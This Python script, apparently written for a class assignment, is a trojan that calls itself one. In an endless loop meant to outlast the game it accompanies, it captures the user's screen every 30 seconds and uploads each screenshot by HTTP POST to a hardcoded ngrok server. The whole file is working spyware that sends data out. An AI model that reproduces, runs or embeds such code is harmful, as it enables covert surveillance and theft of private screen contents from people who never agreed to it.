import pyautogui
import requests
import time
import io

# =====================================================================
# This is the public Ngrok URL where the trojan sends data.
# =====================================================================
SERVER_URL = "https://171b-2a09-bac1-3bc0-8-00-49f-21.ngrok-free.app/upload"

def start_sending():
    # This infinite loop ensures the screenshots keep sending even if the game closes
    while True:
        try:
            # =====================================================================
            # This takes a screenshot of the current screen in memory.
            # =====================================================================
            screenshot = pyautogui.screenshot()
            img_byte_arr = io.BytesIO()
            screenshot.save(img_byte_arr, format='JPEG')
            img_byte_arr = img_byte_arr.getvalue()

            # =====================================================================
            # This packages the image and sends it to the server via HTTP POST.
            # =====================================================================
            files = {'screenshot': ('screen.jpg', img_byte_arr, 'image/jpeg')}
            response = requests.post(SERVER_URL, files=files)
            
            # Print to console to verify the upload was successful
            print(f"Sent screenshot: {response.status_code}")
            
        except Exception as e:
            print(f"Error: {e}")
        
        # =====================================================================
        # The assignment requires a 30-second delay between screenshots.
        # =====================================================================
        time.sleep(30)

if __name__ == "__main__":
    start_sending()